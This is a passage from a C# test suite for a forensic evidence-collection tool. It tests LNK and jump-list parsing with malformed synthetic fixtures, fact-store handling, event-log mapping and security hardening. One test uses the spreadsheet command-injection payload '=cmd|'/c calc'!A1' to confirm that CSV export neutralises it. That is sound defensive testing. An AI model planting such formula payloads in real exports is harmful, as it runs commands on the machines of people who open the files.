            set(104,48); set(112,20);
            byte[] share = System.Text.Encoding.ASCII.GetBytes(@"\\server\share"); Array.Copy(share,0,unc,124,share.Length);
            unc[152]=(byte)'x';
            for (int length = 76; length < 160; length++)
                if (IR_Collect.Analysis.TreeLnkParser.Parse(unc.Take(length).ToArray()).Fields.Count != 0) return false;
            // Unicode suffix starts at offset 36; no terminator, including an odd byte tail.
            foreach (int length in new[] { 115, 116 })
            {
                byte[] wide = new byte[length];
                Array.Copy(unc, wide, 76);
                Array.Copy(BitConverter.GetBytes((uint)(length - 76)), 0, wide, 76, 4);
                Array.Copy(BitConverter.GetBytes((uint)36), 0, wide, 80, 4);
                Array.Copy(BitConverter.GetBytes((uint)36), 0, wide, 108, 4);
                for (int offset = 112; offset < length; offset++) wide[offset] = 65;
                if (IR_Collect.Analysis.TreeLnkParser.Parse(wide).Fields.Count != 0) return false;
            }
            var network = IR_Collect.Analysis.TreeLnkParser.Parse(unc).Fields;
            if (!network.ContainsKey("NetworkShare") || network["DriveType"] != "network") return false;
            string root = System.IO.Path.Combine(System.IO.Path.GetTempPath(), "lnk-synthetic-" + Guid.NewGuid().ToString("N"));
            try
            {
                string rel = "C/Users/profile/AppData/Roaming/Microsoft/Windows/Recent/sample.lnk";
                string file = System.IO.Path.Combine(root, rel.Replace('/', System.IO.Path.DirectorySeparatorChar));
                System.IO.Directory.CreateDirectory(System.IO.Path.GetDirectoryName(file)); System.IO.File.WriteAllBytes(file,unc);
                var warnings = new List<string>();
                var tree = IR_Collect.Analysis.WindowsTreeIntake.Inspect(root, new[] { new IR_Collect.Analysis.EvidenceFile { RelPath=rel, SizeBytes=unc.Length } }, warnings);
                if(tree != null) return false;
                var manifest = new List<IR_Collect.Analysis.EvidenceFile>();
                manifest.Add(new IR_Collect.Analysis.EvidenceFile { RelPath = "C/Windows/System32/config/SYSTEM", SizeBytes = 1 });
                for (int index = 0; index < 5001; index++)
                    manifest.Add(new IR_Collect.Analysis.EvidenceFile { RelPath = "C/Users/profile/Desktop/" + index.ToString("D4") + ".lnk", SizeBytes = 160 });
                tree = IR_Collect.Analysis.WindowsTreeIntake.Inspect(root, manifest, warnings);
                if (tree == null || tree.LnkFiles.Count != 5000 || !warnings.Any(w => w.Contains("5,000"))) return false;
                tree.LnkFiles.Clear();
                tree.LnkFiles.Add(new IR_Collect.Analysis.TreeLnkFile { FilePath = file, Profile = "profile", OriginalPath = rel, RelativePath = rel.Substring(2) });
                tree.SystemHivePath = null;
                var caseData = new IR_Collect.Analysis.CaseData { ExtractPath = root, WindowsTree = tree };
                DateTime stamp = new DateTime(2020, 1, 2, 3, 4, 5, DateTimeKind.Utc);
                caseData.MftEntries.Add(new IR_Collect.MFT.MftParser.MftEntry { InUse = true, FullPath = rel.Substring(2).Replace('/', (char)92), StdCreated = stamp, StdModified = stamp, StdAccessed = stamp });
                var facts = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData);
                var linkFact = facts.Facts.Single(f => f.Source == "RecentFiles");
                if (!linkFact.ParserNote.Contains("$MFT")) return false;
                foreach (string timeKey in new[] { "LnkCreated", "LnkModified", "LnkAccessed" })
                    if (!linkFact.EntityRefs.Any(e => e.Type == timeKey && e.Value == stamp.ToString("o"))) return false;
                caseData.MftEntries[0].FullPath = @"\Backup\" + rel.Substring(2).Replace('/', (char)92);
                var backup = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData).Facts.Single(f => f.Source == "RecentFiles");
                if (!backup.ParserNote.Contains("no unique in-use")) return false;
                caseData.MftEntries[0].FullPath = rel.Substring(2).Replace('/', (char)92);
                tree.LnkFiles[0].OriginalPath = "C/Users/profile/Desktop/100% original.lnk";
                var renamed = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData).Facts.Single(f => f.Source == "RecentFiles");
                if (!renamed.EntityRefs.Any(e => e.Type == "LnkFileName" && e.Value == "100% original.lnk")) return false;
                caseData.MftEntries[0].InUse = false;
                var fallback = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData).Facts.Single(f => f.Source == "RecentFiles");
                if (!fallback.ParserNote.Contains("no unique in-use")) return false;
                caseData.MftEntries.Add(new IR_Collect.MFT.MftParser.MftEntry { InUse = true, FullPath = caseData.MftEntries[0].FullPath, StdCreated = stamp, StdModified = stamp, StdAccessed = stamp });
                var live = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData).Facts.Single(f => f.Source == "RecentFiles");
                if (!live.EntityRefs.Any(e => e.Type == "LnkModified" && e.Value == stamp.ToString("o"))) return false;
                caseData.MftEntries[0].InUse = true;
                var ambiguous = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData).Facts.Single(f => f.Source == "RecentFiles");
                if (!ambiguous.ParserNote.Contains("no unique in-use") || ambiguous.EntityRefs.Any(e => e.Type == "ParserNote")) return false;
                byte[] textLink = new byte[76 + 2 + 10000];
                BitConverter.GetBytes(76).CopyTo(textLink, 0);
                new Guid("00021401-0000-0000-C000-000000000046").ToByteArray().CopyTo(textLink, 4);
                BitConverter.GetBytes(4).CopyTo(textLink, 20);
                BitConverter.GetBytes((ushort)10000).CopyTo(textLink, 76);
                for (int i = 78; i < textLink.Length; i++) textLink[i] = 65;
                var asciiFields = IR_Collect.Analysis.TreeLnkParser.Parse(textLink).Fields;
                if (asciiFields.ContainsKey("ParserNote") || asciiFields["Description"].Length != 4096 || !asciiFields.ContainsKey("DescriptionNote")) return false;
                for (int i = 78; i < textLink.Length; i++) textLink[i] = 128;
                var ansiFields = IR_Collect.Analysis.TreeLnkParser.Parse(textLink).Fields;
                if (ansiFields["Description"][0] != '?' || ansiFields["RawBytesHex"].Length != 8192 || !ansiFields.ContainsKey("RawBytesHexNote") || !ansiFields["ParserNote"].Contains("source code page unknown")) return false;
                string unicodeText = new string('A', 4095) + char.ConvertFromUtf32(0x1F600);
                byte[] unicodeLink = new byte[78 + unicodeText.Length * 2];
                Array.Copy(textLink, unicodeLink, 76);
                BitConverter.GetBytes(132).CopyTo(unicodeLink, 20);
                BitConverter.GetBytes((ushort)unicodeText.Length).CopyTo(unicodeLink, 76);
                System.Text.Encoding.Unicode.GetBytes(unicodeText).CopyTo(unicodeLink, 78);
                System.IO.File.WriteAllBytes(file, unicodeLink);
                var unicodeFact = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData).Facts.Single(f => f.Source == "RecentFiles");
                if (unicodeFact.EntityRefs.Single(e => e.Type == "Description").Value.Length != 4095) return false;
                new System.Text.UTF8Encoding(false, true).GetBytes(SerializeFactJson(unicodeFact));
                System.IO.File.WriteAllBytes(file, textLink);
                var templateLink = tree.LnkFiles[0];
                for (int i = 1; i < 5000; i++) tree.LnkFiles.Add(templateLink);
                var bounded = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData);
                if (bounded.Facts.Count(f => f.Source == "RecentFiles") >= 5000 || !caseData.LoadWarnings.Any(w => w.Contains("text-budget-limited"))) return false;
                tree.LnkFiles.Clear(); tree.LnkFiles.Add(templateLink);
                System.IO.File.WriteAllBytes(file, new byte[1048577]);
                if (IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(caseData).Facts.Any(f => f.Source == "RecentFiles")) return false;

            }
            finally { if(System.IO.Directory.Exists(root)) System.IO.Directory.Delete(root,true); }
            return IR_Collect.Analysis.WindowsTreeIntake.IsWindowsArtifactPath("C/Users/profile/AppData/Roaming/Microsoft/Windows/Recent/sample.lnk") &&
                IR_Collect.Analysis.WindowsTreeIntake.IsWindowsArtifactPath("C/Users/profile/Desktop/sample.lnk");
        }

        private static bool Lnk_parser_reads_unicode_and_ansi_local_base_path()
        {
            int consumed;
            // Modern jump-list LNK: LocalBasePath is Unicode at offset 0x1C â€” must be read there.
            byte[] uni = BuildLnkFixture("C:\\Users\\x\\secret.docx", true);
            string up = IR_Collect.Collectors.JumpListsCollector.TryParseLnkLocalPath(uni, 0, out consumed);
            if (!string.Equals(up, "C:\\Users\\x\\secret.docx", StringComparison.Ordinal)) return false;
            // Legacy ANSI LocalBasePath (offset 0x10) still parses.
            byte[] ansi = BuildLnkFixture("C:\\temp\\a.txt", false);
            string ap = IR_Collect.Collectors.JumpListsCollector.TryParseLnkLocalPath(ansi, 0, out consumed);
            return string.Equals(ap, "C:\\temp\\a.txt", StringComparison.Ordinal);
        }

        private static bool JumpList_ole_cfb_reassembles_regular_and_mini_streams()
        {
            const string miniPath = @"C:\Users\alice\Recent\mini.txt";
            const string fragmentedPath = @"Z:\Evidence\fragmented-target.docx";
            byte[] cfb = BuildJumpListCfbFixture(miniPath, fragmentedPath);
            JumpListPathExtractionResult extraction = JumpListsCollector.ExtractJumpListPathsWithDiagnostics(cfb);
            return string.Equals(extraction.ParserMode, "OLE-CFB", StringComparison.Ordinal) &&
                !extraction.FallbackUsed &&
                extraction.Paths.Contains(miniPath, StringComparer.OrdinalIgnoreCase) &&
                extraction.Paths.Contains(fragmentedPath, StringComparer.OrdinalIgnoreCase);
        }

        private static bool JumpList_ole_cfb_malformed_chains_degrade_safely()
        {
            byte[] cfb = BuildJumpListCfbFixture(@"C:\mini.txt", @"Y:\fragmented.bin");
            // FAT sector is sector 0 at file offset 512. Make regular stream sector 4 self-reference.
            WriteCfbUInt32(cfb, 512 + (4 * 4), 4u);
            OleCompoundFileResult parsed = OleCompoundFileReader.Read(cfb);
            if (!parsed.IsCompoundFile || parsed.IsComplete || parsed.Streams.Count != 2 ||
                !parsed.Warnings.Any(x => x.IndexOf("cyclic", StringComparison.OrdinalIgnoreCase) >= 0))
                return false;

            byte[] outOfRange = BuildJumpListCfbFixture(@"C:\mini.txt", @"Y:\fragmented.bin");
            WriteCfbUInt32(outOfRange, 512 + (4 * 4), 99u);
            OleCompoundFileResult rangeParsed = OleCompoundFileReader.Read(outOfRange);
            return rangeParsed.IsCompoundFile && !rangeParsed.IsComplete &&
                rangeParsed.Warnings.Any(x => x.IndexOf("invalid sector", StringComparison.OrdinalIgnoreCase) >= 0);
        }

        private static bool JumpList_scan_finds_multiple_nonzero_offset_lnks()
        {
            const string firstPath = @"C:\one.txt";
            const string secondPath = @"D:\two.txt";
            byte[] first = BuildLnkFixture(firstPath, true);
            byte[] second = BuildLnkFixture(secondPath, true);
            byte[] data = Enumerable.Repeat((byte)0xAA, 64 + first.Length + 8 + second.Length).ToArray();
            Buffer.BlockCopy(first, 0, data, 64, first.Length);
            Buffer.BlockCopy(second, 0, data, 64 + first.Length + 8, second.Length);

            int consumed;
            string parsedFirst = JumpListsCollector.TryParseLnkLocalPath(data, 64, out consumed);
            List<string> paths = JumpListsCollector.ExtractPathsFromLnkStructures(data);
            return string.Equals(parsedFirst, firstPath, StringComparison.Ordinal) && consumed == first.Length &&
                paths.Contains(firstPath, StringComparer.OrdinalIgnoreCase) &&
                paths.Contains(secondPath, StringComparer.OrdinalIgnoreCase);
        }

        /// <summary>The scan of a hostile file once took time that grew with the square of its size.</summary>
        private static bool JumpList_text_scan_is_bounded()
        {
            string[] repeated = { "C:\\x\0", "C:\\", "\\\\s\\" };
            var timer = System.Diagnostics.Stopwatch.StartNew();
            foreach (string pattern in repeated)
            {
                byte[] unit = Encoding.ASCII.GetBytes(pattern);
                var data = new byte[4 * 1024 * 1024];
                for (int i = 0; i < data.Length; i++) data[i] = unit[i % unit.Length];
                JumpListPathExtractionResult result = JumpListsCollector.ExtractJumpListPathsWithDiagnostics(data);
                if (result.Paths.Count == 0 || !result.FallbackUsed ||
                    !result.Warnings.Any(w => w.Contains("65536-position limit"))) return false;
            }
            string distinct = string.Concat(Enumerable.Range(0, 20000).Select(i => "C:\\" + i + "\0"));
            JumpListPathExtractionResult capped = JumpListsCollector.ExtractJumpListPathsWithDiagnostics(Encoding.ASCII.GetBytes(distinct));
            return capped.Paths.Count == 4096 && capped.Paths[4095] == "C:\\4095" &&
                capped.Warnings.Any(w => w.Contains("4096-entry limit")) &&
                !capped.Warnings.Any(w => w.Contains("position limit")) && timer.Elapsed.TotalSeconds < 60;
        }

        private static bool JumpList_content_fallback_preserves_destination_types()
        {
            const string url = "https://example.test/evidence?id=42";
            const string knownFolder = "knownfolder:{33E28130-4E1E-4676-835A-98395C3BC3BB} ==> My Pictures";
            byte[] content = Encoding.Unicode.GetBytes("D:\\\0" + url + "\0" + knownFolder + "\0");
            JumpListPathExtractionResult extraction = JumpListsCollector.ExtractJumpListPathsWithDiagnostics(content);
            bool ok = extraction.FallbackUsed &&
                extraction.Paths.Contains(@"D:\", StringComparer.OrdinalIgnoreCase) &&
                extraction.Paths.Contains(url, StringComparer.OrdinalIgnoreCase) &&
                extraction.Paths.Contains(knownFolder, StringComparer.OrdinalIgnoreCase);
            if (!ok)
                throw new InvalidOperationException("Extracted: " + string.Join(" | ", extraction.Paths.ToArray()));
            return true;
        }

        private static byte[] BuildJumpListCfbFixture(string miniPath, string fragmentedPath)
        {
            const int sectorSize = 512;
            const uint FreeSector = 0xFFFFFFFFu;
            const uint EndOfChain = 0xFFFFFFFEu;
            const uint FatSector = 0xFFFFFFFDu;
            const int sectorCount = 12;
            byte[] file = new byte[sectorSize * (sectorCount + 1)];

            byte[] signature = { 0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1 };
            Buffer.BlockCopy(signature, 0, file, 0, signature.Length);
            WriteCfbUInt16(file, 0x18, 0x003E);
            WriteCfbUInt16(file, 0x1A, 3);
            WriteCfbUInt16(file, 0x1C, 0xFFFE);
            WriteCfbUInt16(file, 0x1E, 9);
            WriteCfbUInt16(file, 0x20, 6);
            WriteCfbUInt32(file, 0x28, 0);
            WriteCfbUInt32(file, 0x2C, 1);
            WriteCfbUInt32(file, 0x30, 1);
            WriteCfbUInt32(file, 0x38, 4096);
            WriteCfbUInt32(file, 0x3C, 2);
            WriteCfbUInt32(file, 0x40, 1);
            WriteCfbUInt32(file, 0x44, EndOfChain);
            WriteCfbUInt32(file, 0x48, 0);
            for (int i = 0; i < 109; i++)
                WriteCfbUInt32(file, 0x4C + (i * 4), FreeSector);
            WriteCfbUInt32(file, 0x4C, 0);

            int fatOffset = sectorSize;
            for (int i = 0; i < sectorSize / 4; i++)
                WriteCfbUInt32(file, fatOffset + (i * 4), FreeSector);
            WriteCfbUInt32(file, fatOffset + (0 * 4), FatSector);
            WriteCfbUInt32(file, fatOffset + (1 * 4), EndOfChain);
            WriteCfbUInt32(file, fatOffset + (2 * 4), EndOfChain);
            WriteCfbUInt32(file, fatOffset + (3 * 4), EndOfChain);

            int[] fragmentedChain = { 4, 7, 5, 9, 6, 11, 8, 10 };
            for (int i = 0; i < fragmentedChain.Length; i++)
            {
                uint next = i + 1 < fragmentedChain.Length ? (uint)fragmentedChain[i + 1] : EndOfChain;
                WriteCfbUInt32(file, fatOffset + (fragmentedChain[i] * 4), next);
            }

            byte[] miniLnk = BuildLnkFixture(miniPath, true);
            int miniSectorCount = (miniLnk.Length + 63) / 64;
            int miniFatOffset = sectorSize * 3;
            for (int i = 0; i < sectorSize / 4; i++)
                WriteCfbUInt32(file, miniFatOffset + (i * 4), FreeSector);
            for (int i = 0; i < miniSectorCount; i++)
                WriteCfbUInt32(file, miniFatOffset + (i * 4), i + 1 < miniSectorCount ? (uint)(i + 1) : EndOfChain);

            int rootMiniStreamOffset = sectorSize * 4;
            Buffer.BlockCopy(miniLnk, 0, file, rootMiniStreamOffset, miniLnk.Length);

            byte[] fragmentedLnk = BuildLnkFixture(fragmentedPath, true);
            byte[] regularStream = new byte[4096];
            Buffer.BlockCopy(fragmentedLnk, 0, regularStream, 480, fragmentedLnk.Length);
            for (int i = 0; i < fragmentedChain.Length; i++)
            {
                int physicalOffset = (fragmentedChain[i] + 1) * sectorSize;
                Buffer.BlockCopy(regularStream, i * sectorSize, file, physicalOffset, sectorSize);
            }

            int directoryOffset = sectorSize * 2;
            WriteCfbDirectoryEntry(file, directoryOffset, "Root Entry", 5, 3,
                (ulong)(miniSectorCount * 64));
            WriteCfbDirectoryEntry(file, directoryOffset + 128, "1", 2, 0, (ulong)miniLnk.Length);
            WriteCfbDirectoryEntry(file, directoryOffset + 256, "2", 2, 4, 4096);
            return file;
        }

        private static void WriteCfbDirectoryEntry(byte[] data, int offset, string name, byte type,
            uint startSector, ulong streamSize)
        {
            byte[] nameBytes = Encoding.Unicode.GetBytes((name ?? "") + "\0");
            int copyLength = Math.Min(nameBytes.Length, 64);
            Buffer.BlockCopy(nameBytes, 0, data, offset, copyLength);
            WriteCfbUInt16(data, offset + 64, (ushort)copyLength);
            data[offset + 66] = type;
            data[offset + 67] = 1;
            WriteCfbUInt32(data, offset + 68, 0xFFFFFFFFu);
            WriteCfbUInt32(data, offset + 72, 0xFFFFFFFFu);
            WriteCfbUInt32(data, offset + 76, 0xFFFFFFFFu);
            WriteCfbUInt32(data, offset + 116, startSector);
            WriteCfbUInt32(data, offset + 120, (uint)(streamSize & 0xFFFFFFFFuL));
            WriteCfbUInt32(data, offset + 124, (uint)(streamSize >> 32));
        }

        private static void WriteCfbUInt16(byte[] data, int offset, ushort value)
        {
            data[offset] = (byte)(value & 0xFF);
            data[offset + 1] = (byte)(value >> 8);
        }

        private static void WriteCfbUInt32(byte[] data, int offset, uint value)
        {
            data[offset] = (byte)(value & 0xFF);
            data[offset + 1] = (byte)((value >> 8) & 0xFF);
            data[offset + 2] = (byte)((value >> 16) & 0xFF);
            data[offset + 3] = (byte)((value >> 24) & 0xFF);
        }

        private static bool RunToFile_streams_output_and_cleans_on_failure()
        {
            string dir = CreateTempDir("IRCollectRunToFile_");
            try
            {
                // Success: output is streamed to the file.
                string ok = Path.Combine(dir, "ok.txt");
                Collector.CommandHelper.RunToFile("echo", "STREAMOK", ok);
                if (!File.Exists(ok) || File.ReadAllText(ok).IndexOf("STREAMOK", StringComparison.Ordinal) < 0) return false;

                // Failure: a non-zero exit must throw and leave NO partial file (all-or-nothing).
                string bad = Path.Combine(dir, "bad.txt");
                bool threw = false;
                try { Collector.CommandHelper.RunToFile("cmd", "/c exit 3", bad); }
                catch { threw = true; }
                return threw && !File.Exists(bad);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool MemoryRecord_args_governance_note_round_trips()
        {
            string dir = CreateTempDir("IRCollectMemNote_");
            try
            {
                string p = Path.Combine(dir, "memory_acquisition.json");
                var rec = new MemoryAcquisitionRecord { Status = "complete", ArgsGovernanceNote = MemoryHandoffHelper.ArgsGovernanceNote };
                MemoryAcquisitionRecord.SaveToFile(rec, p);
                var back = MemoryAcquisitionRecord.TryLoad(p);
                return back != null
                    && !string.IsNullOrEmpty(back.ArgsGovernanceNote)
                    && back.ArgsGovernanceNote.IndexOf("operator-supplied", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool CsvExport_neutralizes_formula_injection()
        {
            // Dangerous leading chars get a single-quote prefix; field stays quoted.
            if (CsvUtils.EscapeFieldForExport("=cmd|'/c calc'!A1") != "\"'=cmd|'/c calc'!A1\"") return false;
            if (CsvUtils.EscapeFieldForExport("+1") != "\"'+1\"") return false;
            if (CsvUtils.EscapeFieldForExport("-2") != "\"'-2\"") return false;
            if (CsvUtils.EscapeFieldForExport("@x") != "\"'@x\"") return false;
            if (CsvUtils.EscapeFieldForExport("\tTabbed") != "\"'\tTabbed\"") return false;
            // Normal value: quoted, no prefix (forensic value unchanged).
            if (CsvUtils.EscapeFieldForExport("C:\\Windows\\system32") != "\"C:\\Windows\\system32\"") return false;
            // Embedded double-quote is doubled (RFC 4180).
            if (CsvUtils.EscapeFieldForExport("a\"b") != "\"a\"\"b\"") return false;
            // Null/empty -> empty quoted field.
            if (CsvUtils.EscapeFieldForExport("") != "\"\"") return false;
            if (CsvUtils.EscapeFieldForExport(null) != "\"\"") return false;
            return true;
        }

        private static bool ConfigAcl_hardening_keeps_file_readable_and_no_throw()
        {
            string dir = CreateTempDir("IRCollectCfgAcl_");
            try
            {
                string f = Path.Combine(dir, "config.ini");
                File.WriteAllText(f, "AiApiKey=secret123\nUploadApiKey=topsecret\n");
                ConfigManager.TryRestrictAclToCurrentUser(f); // best-effort; must not throw
                // We grant ourselves FullControl, so read-back must still work (not locked out).
                string back = File.ReadAllText(f);
                return back.IndexOf("AiApiKey=secret123", StringComparison.Ordinal) >= 0;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool SqliteModule_unsigned_or_missing_dll_is_rejected()
        {
            string dir = CreateTempDir("IRCollectSqliteSig_");
            try
            {
                // A planted, unsigned System.Data.SQLite.dll must be refused (anti-DLL-planting gate).
                string dll = Path.Combine(dir, "System.Data.SQLite.dll");
                File.WriteAllBytes(dll, new byte[] { 0x4D, 0x5A, 0x90, 0x00, 0x01, 0x02, 0x03, 0x04 }); // junk, unsigned
                if (FactStorePersistence.IsTrustedSqliteModule(dll)) return false;
                // A missing file is also rejected (fail-safe).
                if (FactStorePersistence.IsTrustedSqliteModule(Path.Combine(dir, "does_not_exist.dll"))) return false;
                return true;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool FactStore_AppendFacts_swaps_without_mutating_old_reference()
        {
            var store = new FactStore();
            var f1 = new Fact("a", DateTime.MinValue, "S1", "X");
            f1.EntityRefs.Add(new EntityRef("Path", "p1"));
            store.Facts.Add(f1);
            store.BuildEntityIndex();

            // References a concurrent reader would grab before a mutation.
            var oldFacts = store.Facts;
            var oldIndex = store.EntityIndex;

            var f2 = new Fact("b", DateTime.MinValue, "S2", "Y");
            f2.EntityRefs.Add(new EntityRef("Path", "p2"));
            store.AppendFacts(new List<Fact> { f2 });

            return oldFacts.Count == 1                         // old snapshot not mutated in place
                && oldIndex.Count == 1
                && !ReferenceEquals(store.Facts, oldFacts)     // references were swapped
                && !ReferenceEquals(store.EntityIndex, oldIndex)
                && store.Facts.Count == 2
                && store.GetByEntity("Path", "p1").Count == 1
                && store.GetByEntity("Path", "p2").Count == 1;
        }

        private static bool FactStore_concurrent_append_and_read_no_exception()
        {
            var store = new FactStore();
            var seed = new Fact("seed", DateTime.MinValue, "S", "X");
            seed.EntityRefs.Add(new EntityRef("Path", "p"));
            store.Facts.Add(seed);
            store.BuildEntityIndex();

            Exception readerError = null;
            int stop = 0;
            var reader = new System.Threading.Thread(delegate()
            {
                try
                {
                    while (System.Threading.Volatile.Read(ref stop) == 0)
                    {
                        var snap = store.Facts; // snapshot reference, then enumerate it
                        int n = 0;
                        foreach (var f in snap) { if (f != null && f.Source != null) n++; }
                        store.GetByEntity("Path", "p");
                        store.GetByTimeRange(DateTime.MinValue, DateTime.MaxValue);
                    }
                }
                catch (Exception ex) { readerError = ex; }
            });
            reader.IsBackground = true;
            reader.Start();

            for (int i = 0; i < 300 && readerError == null; i++)
            {
                var f = new Fact("f" + i, DateTime.MinValue, "S", "X");
                f.EntityRefs.Add(new EntityRef("Path", "p" + i));
                store.AppendFacts(new List<Fact> { f });
            }
            System.Threading.Volatile.Write(ref stop, 1);
            reader.Join(5000);
            return readerError == null && store.Facts.Count >= 300;
        }

        private static string SerializeFactJson(Fact f)
        {
            var ser = new System.Runtime.Serialization.Json.DataContractJsonSerializer(typeof(Fact));
            using (var ms = new MemoryStream())
            {
                ser.WriteObject(ms, f);
                return Encoding.UTF8.GetString(ms.ToArray());
            }
        }

        private static bool FactStoreLoad_skips_bad_rows_keeps_good()
        {
            string json = SerializeFactJson(new Fact("id1", new DateTime(2024, 1, 1, 0, 0, 0, DateTimeKind.Utc), "EventLog", "Observed"));
            var rows = new List<Dictionary<string, object>>
            {
                // good
                new Dictionary<string, object> { { "Id", "id1" }, { "Time", "2024-01-01T00:00:00Z" }, { "Source", "EventLog" }, { "DetailsJson", json }, { "SchemaVersion", FactStorePersistence.SchemaVersion } },
                // bad: missing SchemaVersion
                new Dictionary<string, object> { { "Id", "id2" }, { "DetailsJson", json } },
                // bad: unparseable DetailsJson (valid schema)
                new Dictionary<string, object> { { "Id", "id3" }, { "DetailsJson", "{ not json" }, { "SchemaVersion", FactStorePersistence.SchemaVersion } },
                // bad: null DetailsJson (valid schema)
                new Dictionary<string, object> { { "Id", "id4" }, { "DetailsJson", null }, { "SchemaVersion", FactStorePersistence.SchemaVersion } },
            };
            int skipped;
            FactStore store = FactStorePersistence.BuildStoreFromRows(rows, "case", "host", "", out skipped);
            return store != null && store.Facts.Count == 1 && skipped == 3;
        }

        private static bool FactStoreLoad_unsupported_schema_throws()
        {
            var rows = new List<Dictionary<string, object>>
            {
                new Dictionary<string, object> { { "DetailsJson", "{}" }, { "SchemaVersion", 999999 } },
            };
            try { int s; FactStorePersistence.BuildStoreFromRows(rows, "c", "h", "", out s); return false; }
            catch (InvalidDataException) { return true; }
        }

        private static bool FactStoreLoad_all_unreadable_rows_throws()
        {
            var rows = new List<Dictionary<string, object>>
            {
                new Dictionary<string, object> { { "DetailsJson", null }, { "SchemaVersion", FactStorePersistence.SchemaVersion } },
                new Dictionary<string, object> { { "DetailsJson", "garbage" }, { "SchemaVersion", FactStorePersistence.SchemaVersion } },
            };
            try { int s; FactStorePersistence.BuildStoreFromRows(rows, "c", "h", "", out s); return false; }
            catch (InvalidDataException) { return true; }
        }

        private static bool EventLogLabel_strips_suffix_case_insensitive()
        {
            string input = "Security_FILTERED.CSV";
            string label = ArtifactNames.GetEventLogLabelFromFileName(input);
            return string.Equals(label, "Security", StringComparison.Ordinal);
        }

        private static bool EventLogLabel_keeps_non_suffix_name()
        {
            string input = "Security_filtered.csv.bak";
            string label = ArtifactNames.GetEventLogLabelFromFileName(input);
            return string.Equals(label, input, StringComparison.Ordinal);
        }

        private static bool CaseManager_GetRelativePath_accepts_child()
        {
            string root = Path.Combine(Path.GetTempPath(), "IRCollectRelA_" + Guid.NewGuid().ToString("N"));
            string child = Path.Combine(root, "EventLogs", "Security_filtered.csv");
            try
            {
                Directory.CreateDirectory(Path.GetDirectoryName(child));
                File.WriteAllText(child, "x");
                string rel = InvokeCaseManagerGetRelativePath(root, child);
                return string.Equals(rel, Path.Combine("EventLogs", "Security_filtered.csv"), StringComparison.OrdinalIgnoreCase);
            }
            finally
            {
                TryDeleteDir(root);
            }
        }

        private static bool CaseManager_GetRelativePath_rejects_prefix_sibling()
        {
            string root = Path.Combine(Path.GetTempPath(), "IRCollectRelB_" + Guid.NewGuid().ToString("N"));
            string siblingRoot = root + "_X";
            string siblingFile = Path.Combine(siblingRoot, "outside.csv");
            try
            {
                Directory.CreateDirectory(root);
                Directory.CreateDirectory(siblingRoot);
                File.WriteAllText(siblingFile, "x");
                string rel = InvokeCaseManagerGetRelativePath(root, siblingFile);
                return string.Equals(rel, "outside.csv", StringComparison.OrdinalIgnoreCase);
            }
            finally
            {
                TryDeleteDir(root);
                TryDeleteDir(siblingRoot);
            }
        }

        private static string InvokeCaseManagerGetRelativePath(string root, string path)
        {
            MethodInfo method = typeof(CaseManager).GetMethod("GetRelativePath", BindingFlags.NonPublic | BindingFlags.Static);
            if (method == null) throw new InvalidOperationException("CaseManager.GetRelativePath not found.");
            object value = method.Invoke(null, new object[] { root, path });
            return value as string ?? "";
        }

        private static bool EventLog_1149_message_fallback_adds_target_user()
        {
            string dir = CreateTempDir("IRCollectEvt1149Fallback_");
            try
            {
                string csv = Path.Combine(dir, "TerminalServices_filtered.csv");
                WriteEventLogCsv(csv, new[]
                {
                    BuildEventLogRow(
                        "2026-04-08T10:00:00Z",
                        "1149",
                        "Microsoft-Windows-TerminalServices-RemoteConnectionManager",
                        "RDP authentication succeeded for CONTOSO\\alice from 10.0.0.5.",
                        "ClientAddress=10.0.0.5")
                });

                List<Fact> facts = EventLogNormalizer.ToFacts(csv, "TerminalServices");
                if (facts.Count != 1) return false;

                Fact fact = facts[0];
                return HasEntity(fact, "TargetUser", "CONTOSO\\alice")
                    && HasEntity(fact, "RemoteIP", "10.0.0.5")
                    && string.Equals(fact.Action, "RemoteDesktopAuthenticated", StringComparison.Ordinal);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool EventLog_1149_structured_target_user_is_not_duplicated()
        {
            string dir = CreateTempDir("IRCollectEvt1149Structured_");
            try
            {
                string csv = Path.Combine(dir, "TerminalServices_filtered.csv");
                WriteEventLogCsv(csv, new[]
                {
                    BuildEventLogRow(
                        "2026-04-08T10:01:00Z",
                        "1149",
                        "Microsoft-Windows-TerminalServices-RemoteConnectionManager",
                        "RDP authentication succeeded for CONTOSO\\alice from 10.0.0.5.",
                        "User=alice | Domain=CONTOSO | ClientAddress=10.0.0.5")
                });

                List<Fact> facts = EventLogNormalizer.ToFacts(csv, "TerminalServices");
                if (facts.Count != 1) return false;

                Fact fact = facts[0];
                int targetUserCount = CountEntities(fact, "TargetUser", "CONTOSO\\alice");
                return targetUserCount == 1;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool EventLog_5145_relative_target_name_maps_to_path()
        {
            string dir = CreateTempDir("IRCollectEvt5145_");
            try
            {
                string csv = Path.Combine(dir, "Security_filtered.csv");
                WriteEventLogCsv(csv, new[]
                {
                    BuildEventLogRow(
                        "2026-04-08T10:02:00Z",
                        "5145",
                        "Microsoft-Windows-Security-Auditing",
                        "Share access checked for docs\\secret.txt.",
                        "SubjectDomainName=CONTOSO | SubjectUserName=bob | ShareName=\\\\server\\share | ShareLocalPath=C:\\Shares\\Team | RelativeTargetName=docs\\secret.txt | IpAddress=10.0.0.9 | IpPort=445")
                });

                List<Fact> facts = EventLogNormalizer.ToFacts(csv, "Security");
                if (facts.Count != 1) return false;

                Fact fact = facts[0];
                return HasEntity(fact, "Path", "docs\\secret.txt")
                    && HasEntity(fact, "ShareLocalPath", "C:\\Shares\\Team")
                    && !HasEntity(fact, "ShareLocalPath", "docs\\secret.txt")
